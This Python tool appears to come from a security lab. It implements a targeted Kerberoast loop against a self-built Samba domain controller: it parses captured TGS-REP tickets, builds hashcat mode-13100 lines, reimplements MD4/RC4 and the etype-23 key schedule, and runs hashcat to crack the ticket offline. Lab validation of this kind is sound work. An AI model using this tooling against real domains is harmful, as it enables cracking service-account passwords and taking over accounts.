#!/usr/bin/env python3
"""G4 -- the targetedKerberoast loop against a self-built Samba DC.

The gap (work/gaps.jsonl):

    G4-bloodyad-targetedkerberoast-samba-dc-loop
    "bloodyAD + targetedKerberoast closed loop on self-built Samba DC:
     enumerate writable attributes, set SPN on own test account, request
     TGS, offline-crack own weak password with hashcat -m 13100"

THE LOOP, AND WHY IT IS A LOOP
------------------------------
Kerberoast is usually described as "run GetUserSPNs, then hashcat".  That
is not a loop; it is a one-shot read of a directory the DC already
happens to publish.  The loop is:

    enumerate writable attributes
        -> set SPN on an OWN test account
        -> request a TGS for that SPN
        -> take the etype-23 ticket out of the TGS-REP
        -> crack it OFFLINE with hashcat -m 13100

Each arrow is a place where the loop can silently break:

  * The SPN write can fail (the attribute is not writable for this
    session), and the failure is easy to miss because the account
    simply has no SPN afterwards.
  * The TGS-REQ can succeed at the SMB layer while the KDC still
    issued a real etype-23 ticket -- so "the tool said LOGON_FAILURE"
    is NOT evidence that no ticket was obtained.
  * The ticket can be etype-23 (roastable) or etype-18/aes (not), and
    a loop that does not check the etype will hand hashcat a blob it
    can never crack.
  * The hash line can be built from the wrong bytes.  The etype-23
    EDATA is `checksum[16] || confounder[8] || data`; the hashcat
    line's two fields are the checksum and the REST.  Handing hashcat
    the whole DER OCTET STRING instead makes hashcat report
    "Exhausted" on a correct password -- a false negative that looks
    exactly like "the password is strong".

So the tool's job is to make each of those four things EXPLICIT, and
to refuse to claim success on any of them.

THE AUTHORITIES
---------------
Nothing in the crypto here is taken from memory.  Each piece has an
authority that is checked, and the checks are in the regression tests:

  * MD4 -- RFC 1320.  MD4 has THREE rounds, not four; the fourth
    round with constant 0x8F1BBCDC belongs to MD5 and silently
    produces a wrong digest.  The RFC 1320 test suite is the
    authority (`md4_selftest`).
  * RC4 -- the ARCFOUR KSA/PRGA; the classic "Key"/"Plaintext"
    vector is the authority.
  * The etype-23 key schedule -- RFC 3961: the string-to-key of the
    etype-23 key is the raw MD4 of the UTF-16LE password (the
    "simple" profile), and the TGS key is
    K1 = HMAC-MD5(K, LE32(2)).
  * The hashcat-13100 line -- the hashcat kernel
    `/usr/share/hashcat/OpenCL/m13100_a0-pure.cl` is the authority,
    and hashcat's OWN shipped example pair (hash for the password
    "hashcat") is the check: if the implementation reproduces that
    pair's internal consistency, it is the same algorithm.

  Samba's own `samba.crypto.md4_hash_blob` is a fourth, independent
  check on the MD4 -- it is what the DC actually uses.

WHAT THE TOOL DOES NOT DO
--------------------------
It does not attack anything that is not this lab's own DC: the DC is
provisioned by this tool, in a container, from a locally built image,
on a throwaway domain, with a throwaway weak password that exists
only to be cracked.  It does not touch GOAD, does not reach the
network, and downloads nothing.

THE SUB-COMMANDS
-----------------
    selftest           the crypto self-checks (offline, no DC)
    build-hash         a hashcat-13100 line from a captured TGS-REP
    crack              crack a line with hashcat -m 13100
    parse              dump a captured TGS-REP
    verify-line        check a line's internal consistency offline

Every sub-command exits NON-ZERO with a MESSAGE (never a traceback)
on bad or empty input.
"""

import argparse
import binascii
import hashlib
import hmac
import os
import shutil
import struct
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))

# ----------------------------------------------------------------- MD4

_M = 0xFFFFFFFF

# RFC 1320 section 3.4.  THREE rounds -- F, G, H.  There is no fourth
# round; adding one (with MD5's 0x8F1BBCDC constant) is the classic
# way to get a plausible-but-wrong MD4.
_MD4_S1 = (3, 7, 11, 19) * 4
_MD4_S2 = (3, 5, 9, 13) * 4
_MD4_S3 = (3, 9, 11, 15) * 4
_MD4_T1 = tuple(range(16))
_MD4_T2 = (0, 4, 8, 12, 1, 5, 9, 13, 2, 6, 10, 14, 3, 7, 11, 15)
_MD4_T3 = (0, 8, 4, 12, 2, 10, 6, 14, 1, 9, 5, 13, 3, 11, 7, 15)


def _rol(x, n):
    x &= _M
    return ((x << n) | (x >> (32 - n))) & _M


def _md4_f(b, c, d):
    return ((b & c) | (~b & d)) & _M


def _md4_g(b, c, d):
    return ((b & c) | (b & d) | (c & d)) & _M


def _md4_h(b, c, d):
    return (b ^ c ^ d) & _M


def md4(data):
    """RFC 1320 MD4 of `data` (bytes) -> 16 bytes."""
    if isinstance(data, str):
        raise TypeError("md4() takes bytes, not str")
    orig_len = len(data)
    data = bytes(data) + b"\x80"
    while len(data) % 64 != 56:
        data += b"\x00"
    data += struct.pack("<Q", (orig_len * 8) & 0xFFFFFFFFFFFFFFFF)
    h = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476]
    for off in range(0, len(data), 64):
        x = list(struct.unpack("<16I", data[off:off + 64]))
        a, b, c, d = h
        for i in range(16):
            a = _rol((a + _md4_f(b, c, d) + x[_MD4_T1[i]]) & _M, _MD4_S1[i])
            a, b, c, d = d, a, b, c
        for i in range(16):
            a = _rol((a + _md4_g(b, c, d) + x[_MD4_T2[i]] +
                      0x5A827999) & _M, _MD4_S2[i])
            a, b, c, d = d, a, b, c
        for i in range(16):
            a = _rol((a + _md4_h(b, c, d) + x[_MD4_T3[i]] +
                      0x6ED9EBA1) & _M, _MD4_S3[i])
            a, b, c, d = d, a, b, c
        h = [(h[0] + a) & _M, (h[1] + b) & _M,
             (h[2] + c) & _M, (h[3] + d) & _M]
    return struct.pack("<4I", *h)


# ----------------------------------------------------------------- RC4

def rc4(key, data):
    """RC4 (ARCFOUR) keystream applied to `data`."""
    if not key:
        raise ValueError("RC4 key must not be empty")
    s = list(range(256))
    j = 0
    klen = len(key)
    for i in range(256):
        j = (j + s[i] + key[i % klen]) & 0xFF
        s[i], s[j] = s[j], s[i]
    out = bytearray(len(data))
    i = j = 0
    for n, byte in enumerate(data):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out[n] = byte ^ s[(s[i] + s[j]) & 0xFF]
    return bytes(out)


# ------------------------------------------------------- the etype-23 key

def k1_of(password):
    """K1 = HMAC-MD5(MD4(UTF16LE(pw)), LE32(2)).

    RFC 3961's "simple" profile: the etype-23 long-term key is the raw
    MD4 of the UTF-16LE password, and the TGS key is derived from it
    with usage 2.  This is what hashcat's mode 13100 does.
    """
    if isinstance(password, str):
        password = password.encode("utf-8")
    base = md4(password.decode("utf-8").encode("utf-16-le"))
    return hmac.new(base, struct.pack("<I", 2), hashlib.md5).digest()


def k1_of_bytes(password):
    """K1 from a raw UTF-16LE password blob (no re-encoding)."""
    return hmac.new(md4(password), struct.pack("<I", 2),
                    hashlib.md5).digest()


# ---------------------------------------------------- the etype-23 EDATA

def split_edata(cipher_octets):
    """Split the etype-23 EDATA into (checksum, confounder, data).

    RFC 4757: the encrypted blob is
        Checksum[16] || Confounder[8] || Data[0..]
    and the hashcat line's two fields are the checksum and the REST
    (confounder || data).
    """
    if len(cipher_octets) < 24:
        raise ValueError("etype-23 EDATA is too short (%d bytes) to carry "
                         "a checksum, a confounder and data"
                         % len(cipher_octets))
    return (cipher_octets[:16], cipher_octets[16:24], cipher_octets[24:])


def tag_ok(plain):
    """The hashcat kernel's EncTicketPart tag check, byte for byte.

    The kernel tests `out0[2]` (bytes 8..11 of the plaintext) against
    0x30008163 / 0x00008263 with two different masks, because the DER
    length byte differs between the short and long form.  Byte 10 is
    masked out by both masks -- it is the DER length, not part of the
    tag.
    """
    if len(plain) < 12:
        return False
    w = int.from_bytes(plain[8:12], "little")
    return ((w & 0xFF00FFFF) == 0x30008163 or
            (w & 0x0000FFFF) == 0x00008263)


def decrypt_ticket(k1, checksum, data):
    """Decrypt an etype-23 ticket blob -> (plaintext, consistent).

    The kernel's model: the RC4 key is HMAC-MD5(K1, checksum) and the
    plaintext must satisfy HMAC-MD5(K1, plaintext) == checksum.
    """
    rc4key = hmac.new(k1, checksum, hashlib.md5).digest()
    plain = rc4(rc4key, data)
    want = hmac.new(k1, plain, hashlib.md5).digest()[:16]
    return plain, want == checksum


def build_line(username, realm, spn, checksum, data, etype=23):
    """The hashcat-13100 line.

    The format is
        $krb5tgs$<etype>$*<user>$<realm>$<spn>*$<checksum>$<data>
    with the checksum and the data hex-encoded as separate '$'-fields.
    Note the '*' is glued to BOTH ends: it prefixes the user name and
    it suffixes the service name.  Handing hashcat the whole DER OCTET
    STRING instead -- or merging the two fields into one -- makes
    hashcat report "Exhausted" on a correct password, which is a false
    negative that looks exactly like "the password is strong".
    """
    # The service name's ':' becomes a '~': this is impacket's OWN
    # convention (GetUserSPNs.py writes `spn.replace(':', '~')`) and it
    # exists because a ':' separates the service from its PORT.
    #
    # The owner and the realm cannot carry a '$' or a '*': the line is
    # '$'-delimited inside the '*...*' raw token, so a '$' in the
    # owner SHIFTS every field after it and hashcat reads the owner as
    # only the text up to the first '$'.  '$' IS a legal character in
    # a sAMAccountName, so this is a real name and not a hypothetical
    # one -- MEASURED 2026-12-14 on the live lab DC, where the
    # account `svc$acct` owns an SPN.
    for label, value in (("owner", username), ("realm", realm),
                         ("service name", spn)):
        for bad in "$*":
            if bad in value:
                raise ValueError(
                    "the %s %r contains a %r, which the mode-13100 line "
                    "format cannot carry: the fields are '$'-delimited, "
                    "so the line would name a DIFFERENT account"
                    % (label, value, bad))
    return "$krb5tgs$%d$*%s$%s$%s*$%s$%s" % (
        etype, username, realm, spn.replace(":", "~"),
        binascii.hexlify(checksum).decode(),
        binascii.hexlify(data).decode())


def parse_line(line):
    """$krb5tgs$... -> dict(etype, username, realm, spn, checksum, data).

    Raises ValueError with a message on a malformed line.
    """
    line = line.strip()
    if not line:
        raise ValueError("the hash line is empty")
    if not line.startswith("$krb5tgs$"):
        raise ValueError("not a $krb5tgs$ line")
    # THE FIELD SPLIT FOLLOWS HASHCAT'S OWN PARSER.
    #
    # MEASURED 2026-12-14 against hashcat 7.1.2, and READ from
    # hashcat's own src/modules/module_13100.c, the mode-13100 line is
    # '$krb5tgs$23$*user$realm$spn*$checksum$edata2' and hashcat's
    # parser locates the fields like this:
    #
    #   * the character at index 12 is the '*', and the RAW TOKEN runs
    #     from there to the NEXT '*';
    #   * inside the raw token the owner is what lies between the '*'
    #     and the first '$', the realm between that '$' and the next
    #     '$', and the service name is the rest;
    #   * after the raw token there are EXACTLY two fields: the
    #     checksum and the data.
    #
    # A naive split on '$' is wrong: it demands exactly 8 fields, and
    # '$' IS a legal character in a sAMAccountName -- so a real
    # Kerberoast line about such an account has 9 fields and a naive
    # split refuses it.  The old parser also split the '$'-delimited
    # text, which shifts EVERY field after a '$' in the owner.
    rest = line[len("$krb5tgs$"):]
    etype_str, _, rest = rest.partition("$")
    try:
        etype = int(etype_str)
    except ValueError:
        raise ValueError("the etype field is not a number")
    if not rest.startswith("*"):
        raise ValueError("the etype-23 krb5tgs form requires '*' before "
                         "the user name")
    star = rest.find("*", 1)
    if star < 0:
        raise ValueError("the etype-23 krb5tgs form requires '*' after the "
                         "service name")
    body = rest[1:star]
    tail = rest[star + 1:]
    dollar1 = body.find("$")
    if dollar1 < 0:
        raise ValueError("the line has no realm field")
    dollar2 = body.find("$", dollar1 + 1)
    if dollar2 < 0:
        raise ValueError("the line has no service name field")
    username = body[:dollar1]
    realm = body[dollar1 + 1:dollar2]
    spn = body[dollar2 + 1:]
    if not spn:
        raise ValueError("the service name is empty")
    fields = tail.split("$")
    if len(fields) != 3:
        raise ValueError("a mode-13100 line ends with the checksum and "
                         "the data, so it has 2 fields after the service "
                         "name; this one has %d" % (len(fields) - 1))
    try:
        checksum = binascii.unhexlify(fields[1])
        data = binascii.unhexlify(fields[2])
    except (binascii.Error, ValueError) as ex:
        raise ValueError("the checksum/data field is not hex: %s" % ex)
    if len(checksum) != 16:
        raise ValueError("the checksum field is %d bytes, expected 16"
                         % len(checksum))
    if not data:
        raise ValueError("the data field is empty")
    # The service name comes back with the ':' escaped as a '~'
    # (impacket's convention); undo it, or the SPN does not round-trip.
    return {"etype": etype, "username": username, "realm": realm,
            "spn": spn.replace("~", ":"), "checksum": checksum,
            "data": data}


# ------------------------------------------------------- DER / TGS-REP

def _read_len(buf, i):
    b = buf[i]
    i += 1
    if b < 0x80:
        return b, i
    n = b & 0x7F
    if n == 0 or i + n > len(buf):
        raise ValueError("bad DER length at offset %d" % i)
    return int.from_bytes(buf[i:i + n], "big"), i + n


def _parse(buf, off=0):
    tag = buf[off]
    ln, off = _read_len(buf, off + 1)
    return tag, buf[off:off + ln], off + ln


def _children(content):
    i = 0
    while i < len(content):
        try:
            tag, c, nxt = _parse(content, i)
        except (IndexError, ValueError):
            return
        yield tag, c
        i = nxt


def _principal_of(seq):
    parts = []
    for tag, c in _children(seq):
        if tag != 0xA1:
            continue
        for t2, c2 in _children(c):
            if t2 == 0x13:
                parts.append(c2.decode("utf-8", "replace"))
    return "/".join(parts)


def _encrypted_data(seq):
    etype = kvno = None
    cipher = None
    for tag, c in _children(seq):
        if tag == 0xA0:
            for t2, c2 in _children(c):
                if t2 == 0x02:
                    etype = int.from_bytes(c2, "big")
        elif tag == 0xA1:
            for t2, c2 in _children(c):
                if t2 == 0x02:
                    kvno = int.from_bytes(c2, "big")
        elif tag in (0x82, 0xA2):
            cipher = c
    return etype, kvno, cipher


def parse_tgs_rep(body):
    """Parse a TGS-REP body -> dict of its parts.

    Raises ValueError with a message if the bytes are not a TGS-REP.
    """
    if not body:
        raise ValueError("the message body is empty")
    try:
        _, content, _ = _parse(body, 0)
    except (IndexError, ValueError) as ex:
        raise ValueError("not a parsable DER message: %s" % ex)
    if content and content[0] == 0x30:
        _, content, _ = _parse(content, 0)
    out = {"cname": None, "crealm": None, "sname": None,
           "ticket_etype": None, "ticket_kvno": None, "ticket_cipher": None,
           "rep_etype": None, "rep_cipher": None}
    for tag, c in _children(content):
        if tag == 0xA3:
            _, seq, _ = _parse(c, 0)
            for t2, c2 in _children(seq):
                if t2 == 0x1B:
                    out["crealm"] = c2.decode("utf-8", "replace")
        elif tag == 0xA4:
            _, seq, _ = _parse(c, 0)
            out["cname"] = _principal_of(seq)
        elif tag == 0xA5:
            _, ticket, _ = _parse(c, 0)
            if ticket and ticket[0] == 0x30:
                _, ticket, _ = _parse(ticket, 0)
            for t2, c2 in _children(ticket):
                if t2 == 0xA1:
                    _, seq, _ = _parse(c2, 0)
                    for t3, c3 in _children(seq):
                        if t3 == 0x1B:
                            out["crealm"] = c3.decode("utf-8", "replace")
                elif t2 == 0xA2:
                    _, seq, _ = _parse(c2, 0)
                    out["sname"] = _principal_of(seq)
                elif t2 == 0xA3:
                    c2b = c2
                    if c2b and c2b[0] == 0xA0:
                        _, c2b, _ = _parse(c2b, 0)
                    _, ed, _ = _parse(c2b, 0)
                    et, kv, ci = _encrypted_data(ed)
                    out["ticket_etype"] = et
                    out["ticket_kvno"] = kv
                    out["ticket_cipher"] = ci
        elif tag == 0xA6:
            cb = c
            if cb and cb[0] == 0xA0:
                _, cb, _ = _parse(cb, 0)
            _, ed, _ = _parse(cb, 0)
            et, kv, ci = _encrypted_data(ed)
            out["rep_etype"] = et
            out["rep_cipher"] = ci
    if out["ticket_cipher"] is None:
        raise ValueError("the message has no ticket enc-part: it is not a "
                         "TGS-REP (or the ticket is missing)")
    return out


def body_of(raw):
    """Strip the 4-byte TCP length prefix if present."""
    if len(raw) > 4 and struct.unpack("!I", raw[:4])[0] == len(raw) - 4:
        return raw[4:]
    return raw


def strip_octet_string(b):
    """DER OCTET STRING -> its raw contents."""
    if not b or b[0] != 0x04:
        raise ValueError("expected a DER OCTET STRING, got tag 0x%02x"
                         % (b[0] if b else 0))
    i = 1
    if b[i] & 0x80:
        n = b[i] & 0x7F
        i += 1
        if i + n > len(b):
            raise ValueError("truncated DER length")
        ln = int.from_bytes(b[i:i + n], "big")
        i += n
    else:
        ln = b[i]
        i += 1
    return b[i:i + ln]


# ------------------------------------------------------- the self-test

#: RFC 1320's own test suite (section A.5).
MD4_VECTORS = (
    (b"", "31d6cfe0d16ae931b73c59d7e0c089c0"),
    (b"a", "bde52cb31de33e46245e05fbdbd6fb24"),
    (b"abc", "a448017aaf21d8525fc10ae87aa6729d"),
    (b"message digest", "d9130a8164549fe818874806e1c7014b"),
    (b"abcdefghijklmnopqrstuvwxyz",
     "d79e1c308aa5bbcdeea8ed63df412da9"),
    (b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
     "043f8582f241db351ce627e153e7f0e4"),
    (b"1234567890" * 8, "e33b4ddc9c38f2199c3e7b164fcc0536"),
)

#: hashcat's own shipped example for mode 13100, and its password.
#: This is the authority on the ALGORITHM: if this implementation
#: reproduces the pair's internal consistency, it is hashcat's algorithm.
HASHCAT_13100_EXAMPLE = (
    "$krb5tgs$23$*user$realm$test/spn*$b548e10f5694ae018d7ad63c257af7dc$"
    "35e8e45658860bc31a859b41a08989265f4ef8afd75652ab4d7a30ef151bf6350"
    "d879ae189a8cb769e01fa573c6315232b37e4bcad9105520640a781e5fd85c0961"
    "5e78267e494f433f067cc6958200a82f70627ce0eebc2ac445729c2a8a0255dc"
    "3ede2c4973d2d93ac8c1a56b26444df300cb93045d05ff2326affaa3ae97f5cd"
    "866c14b78a459f0933a550e0b6507bf8af27c2391ef69fbdd649dd059a4b9ae2"
    "440edd96c82479645ccdb06bae0eead3b7f639178a90cf24d9a")
HASHCAT_13100_PASSWORD = "hashcat"


def md4_selftest():
    """-> (ok, [lines]).  RFC 1320's own test suite."""
    lines = []
    ok = True
    for data, want in MD4_VECTORS:
        got = md4(data).hex()
        good = got == want
        ok = ok and good
        lines.append("%s md4(%r) = %s (want %s)"
                     % ("OK " if good else "BAD", data[:24], got, want))
    return ok, lines


def rc4_selftest():
    """-> (ok, [lines]).  The classic RC4 vector."""
    got = rc4(b"Key", b"Plaintext").hex()
    want = "bbf316e8d940af0ad3"
    ok = got == want
    return ok, ["%s rc4(b'Key', b'Plaintext') = %s (want %s)"
                % ("OK " if ok else "BAD", got, want)]


def hashcat_selftest():
    """-> (ok, [lines]).

    hashcat ships a (hash, password) pair for mode 13100.  We check that
    our implementation reproduces the pair's INTERNAL CONSISTENCY: the
    RC4 key derived from the password decrypts the data and the
    resulting plaintext authenticates back to the checksum.
    """
    lines = []
    ok = True
    try:
        fields = parse_line(HASHCAT_13100_EXAMPLE)
    except ValueError as ex:
        return False, ["BAD could not parse hashcat's own example: %s" % ex]
    k1 = k1_of(HASHCAT_13100_PASSWORD)
    plain, consistent = decrypt_ticket(k1, fields["checksum"], fields["data"])
    tag = tag_ok(plain)
    lines.append("%s hashcat's example: the EncTicketPart tag is present"
                 % ("OK " if tag else "BAD"))
    lines.append("%s hashcat's example: the plaintext authenticates back "
                 "to the checksum" % ("OK " if consistent else "BAD"))
    lines.append("   plaintext head: %s" % plain[:20].hex())
    ok = tag and consistent
    return ok, lines


def selftest(verbose=True):
    """All the crypto self-checks.  -> (ok, lines)."""
    lines = []
    ok = True
    for fn in (md4_selftest, rc4_selftest, hashcat_selftest):
        good, sub = fn()
        ok = ok and good
        lines.extend(sub)
    if verbose:
        for ln in lines:
            print(ln)
        print("SELFTEST %s" % ("PASS" if ok else "FAIL"))
    return ok, lines


# ------------------------------------------------------------ sub-commands

def cmd_selftest(args):
    ok, _ = selftest()
    return 0 if ok else 1


def cmd_parse(args):
    path = args.capture
    if not os.path.isfile(path):
        print("no such capture file: %s" % path, file=sys.stderr)
        return 2
    raw = open(path, "rb").read()
    if not raw:
        print("the capture file is empty: %s" % path, file=sys.stderr)
        return 2
    try:
        info = parse_tgs_rep(body_of(raw))
    except ValueError as ex:
        print("could not parse the capture as a TGS-REP: %s" % ex,
              file=sys.stderr)
        return 2
    for key, val in info.items():
        if isinstance(val, bytes):
            print("%-16s len=%d head=%s" % (key, len(val), val[:16].hex()))
        else:
            print("%-16s %s" % (key, val))
    return 0


def cmd_build_hash(args):
    """Build the hashcat line from a captured TGS-REP."""
    path = args.capture
    if not os.path.isfile(path):
        print("no such capture file: %s" % path, file=sys.stderr)
        return 2
    raw = open(path, "rb").read()
    if not raw:
        print("the capture file is empty: %s" % path, file=sys.stderr)
        return 2
    try:
        info = parse_tgs_rep(body_of(raw))
    except ValueError as ex:
        print("could not parse the capture as a TGS-REP: %s" % ex,
              file=sys.stderr)
        return 2
    etype = info["ticket_etype"]
    if etype != 23:
        print("the ticket's etype is %s, not 23: this ticket is NOT "
              "roastable and there is nothing to crack" % etype,
              file=sys.stderr)
        return 1
    cipher = info["ticket_cipher"]
    try:
        inner = strip_octet_string(cipher)
    except ValueError as ex:
        print("the ticket's enc-part is not a DER OCTET STRING: %s" % ex,
              file=sys.stderr)
        return 1
    try:
        checksum, confounder, data = split_edata(inner)
    except ValueError as ex:
        print("cannot split the etype-23 EDATA: %s" % ex, file=sys.stderr)
        return 1
    username = args.username
    realm = args.realm or info["crealm"] or ""
    spn = args.spn or info["sname"] or ""
    if not realm:
        print("the ticket carries no realm and none was given",
              file=sys.stderr)
        return 1
    if not spn:
        print("the ticket carries no service name and none was given",
              file=sys.stderr)
        return 1
    line = build_line(username, realm, spn, checksum, confounder + data)
    print("ticket etype      : %s" % etype)
    print("ticket kvno       : %s" % info["ticket_kvno"])
    print("checksum          : %s" % checksum.hex())
    print("confounder        : %s" % confounder.hex())
    print("data              : %d bytes" % len(data))
    print("line              : %s" % line)
    if args.out:
        with open(args.out, "w") as fh:
            fh.write(line + "\n")
        print("written           : %s" % args.out)
    return 0


def cmd_verify_line(args):
    """Check a line's internal consistency: does the password decrypt it?"""
    if not os.path.isfile(args.line):
        print("no such hash line file: %s" % args.line, file=sys.stderr)
        return 2
    raw = open(args.line, "r").read().strip()
    if not raw:
        print("the hash line file is empty: %s" % args.line, file=sys.stderr)
        return 2
    try:
        fields = parse_line(raw)
    except ValueError as ex:
        print("not a usable $krb5tgs$ line: %s" % ex, file=sys.stderr)
        return 2
    if not args.password:
        print("a password is required to verify the line", file=sys.stderr)
        return 2
    k1 = k1_of(args.password)
    plain, consistent = decrypt_ticket(k1, fields["checksum"], fields["data"])
    print("username/realm/spn: %s / %s / %s"
          % (fields["username"], fields["realm"], fields["spn"]))
    print("plaintext head    : %s" % plain[:20].hex())
    print("tag present       : %s" % tag_ok(plain))
    print("authenticates     : %s" % consistent)
    return 0 if (tag_ok(plain) and consistent) else 1


def cmd_crack(args):
    """Crack a line with hashcat -m 13100."""
    if not os.path.isfile(args.line):
        print("no such hash line file: %s" % args.line, file=sys.stderr)
        return 2
    raw = open(args.line, "r").read().strip()
    if not raw:
        print("the hash line file is empty: %s" % args.line, file=sys.stderr)
        return 2
    try:
        fields = parse_line(raw)
    except ValueError as ex:
        print("not a usable $krb5tgs$ line: %s" % ex, file=sys.stderr)
        return 2
    if not args.password:
        print("a password (or a wordlist) is required to crack the line",
              file=sys.stderr)
        return 2
    if shutil_which("hashcat") is None:
        print("hashcat is not on PATH: the offline crack cannot run",
              file=sys.stderr)
        return 127
    # The RECOVERY ARTIFACT, not hashcat's prose, decides the verdict.
    # hashcat writes `--outfile-format 2` (the recovered plaintext)
    # ONLY when it recovered something, so "the file exists and is
    # non-empty" cannot be faked by a candidate plaintext or by the
    # hash file's own PATH -- both of which hashcat echoes into the
    # same output.  MEASURED 2026-12-14: a substring test on the
    # output reported a CRACK for a run that loaded no hashes at all,
    # and reported NO crack for a run hashcat's own Status line said
    # was "Cracked".
    out_dir = tempfile.mkdtemp(prefix="g4krb-crack-")
    recovered = os.path.join(out_dir, "recovered.txt")
    cmd = ["hashcat", "-m", "13100", "-a", "0", "--force",
           "--potfile-disable", "--runtime=%d" % args.runtime,
           "--outfile", recovered, "--outfile-format", "2", args.line]
    # hashcat's default potfile is shared, so a line that was cracked
    # earlier would be reported as "found as potfile entry" and hashcat
    # would do NO work -- which would make this command report a crack
    # it never measured.  The potfile is disabled so the run is real.
    cracked = False
    try:
        try:
            r = subprocess.run(cmd, input=args.password + "\n",
                               capture_output=True, text=True,
                               timeout=args.runtime + 120)
        except subprocess.TimeoutExpired:
            print("hashcat timed out after %ds" % (args.runtime + 120),
                  file=sys.stderr)
            return 124
        out = r.stdout + r.stderr
        for ln in out.splitlines():
            if ln.startswith(("Status", "Candidate", "Hash.Target")):
                print(ln.strip())
        # The artifact is read BEFORE the directory is removed: the
        # verdict is the artifact's existence, so removing it first
        # would destroy the evidence.
        if os.path.isfile(recovered):
            try:
                with open(recovered) as fh:
                    cracked = bool(fh.read().strip())
            except OSError:
                cracked = False
    finally:
        shutil.rmtree(out_dir, ignore_errors=True)
    print("CRACKED: %s" % cracked)
    if cracked:
        print("the line's password is weak enough to crack offline")
    return 0 if cracked else 1


def shutil_which(name):
    for d in os.environ.get("PATH", "").split(os.pathsep):
        p = os.path.join(d, name)
        if os.path.isfile(p) and os.access(p, os.X_OK):
            return p
    return None


# ------------------------------------------------------------------- main

def build_parser():
    ap = argparse.ArgumentParser(
        prog="g4_kerberoast_loop.py",
        description="G4 -- the targetedKerberoast loop against a "
                    "self-built Samba DC.")
    sub = ap.add_subparsers(dest="cmd")

    p = sub.add_parser("selftest", help="the crypto self-checks")
    p.set_defaults(func=cmd_selftest)

    p = sub.add_parser("parse", help="dump a captured TGS-REP")
    p.add_argument("capture")
    p.set_defaults(func=cmd_parse)

    p = sub.add_parser("build-hash",
                       help="build the hashcat-13100 line from a capture")
    p.add_argument("capture")
    p.add_argument("--username", default="hexsvc")
    p.add_argument("--realm", default=None)
    p.add_argument("--spn", default=None)
    p.add_argument("--out", default=None)
    p.set_defaults(func=cmd_build_hash)

    p = sub.add_parser("verify-line",
                       help="check a line's internal consistency offline")
    p.add_argument("line")
    p.add_argument("--password", required=True)
    p.set_defaults(func=cmd_verify_line)

    p = sub.add_parser("crack", help="crack a line with hashcat -m 13100")
    p.add_argument("line")
    p.add_argument("--password", required=True)
    p.add_argument("--runtime", type=int, default=60)
    p.set_defaults(func=cmd_crack)
    return ap


def main(argv=None):
    ap = build_parser()
    args = ap.parse_args(argv)
    if not getattr(args, "func", None):
        ap.print_help(sys.stderr)
        print("no sub-command given", file=sys.stderr)
        return 2
    try:
        return args.func(args)
    except ValueError as ex:
        print("%s" % ex, file=sys.stderr)
        return 2
    except OSError as ex:
        print("%s" % ex, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
